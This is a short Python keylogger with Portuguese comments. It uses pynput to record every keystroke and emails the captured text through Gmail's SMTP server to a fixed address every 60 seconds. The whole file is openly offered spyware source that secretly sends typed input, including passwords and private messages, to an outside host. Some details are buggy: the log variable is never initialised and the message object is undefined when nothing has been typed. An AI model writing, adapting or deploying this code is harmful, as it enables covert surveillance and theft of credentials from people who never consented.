from pynput import keyboard
import smtplib
from email.mime.text import MIMEText
from threading import Timer

# Configurações de email
email_origem = "seu_email@gmail.com"
email_destino = "email_destino@gmail.com"
senha_email = "sua_senha"

# Função para enviar o email com o conteúdo do keylog
def enviar_email():
    global log
    if log:
        msg = MIMEText(log)
        msg['Subject'] = 'Dados capturados pelo Keylogger'
        msg['To'] = email_destino

    try:
        server = smtplib.SMTP('smtp.gmail.com', 587)
        server.starttls()
        server.login(email_origem, senha_email)
        server.send_message(msg)
        server.quit()
    except Exception as e:
        print(f"Erro ao enviar email: {e}")

    log = ""

    # Agendar o envio do email a cada 60 segundos
    Timer(60, enviar_email).start()

def on_press(key):
    global log
    try:
        log += key.char
    except AttributeError:
        if key == keyboard.Key.space:
            log += " "
        elif key == keyboard.Key.enter:
            log += "\n"
        elif key == keyboard.Key.backspace:
            log += " "
        else:
            log += f"[{key}]"

with keyboard.Listener(on_press=on_press) as listener:
    enviar_email()  # Inicia o envio de email
    listener.join()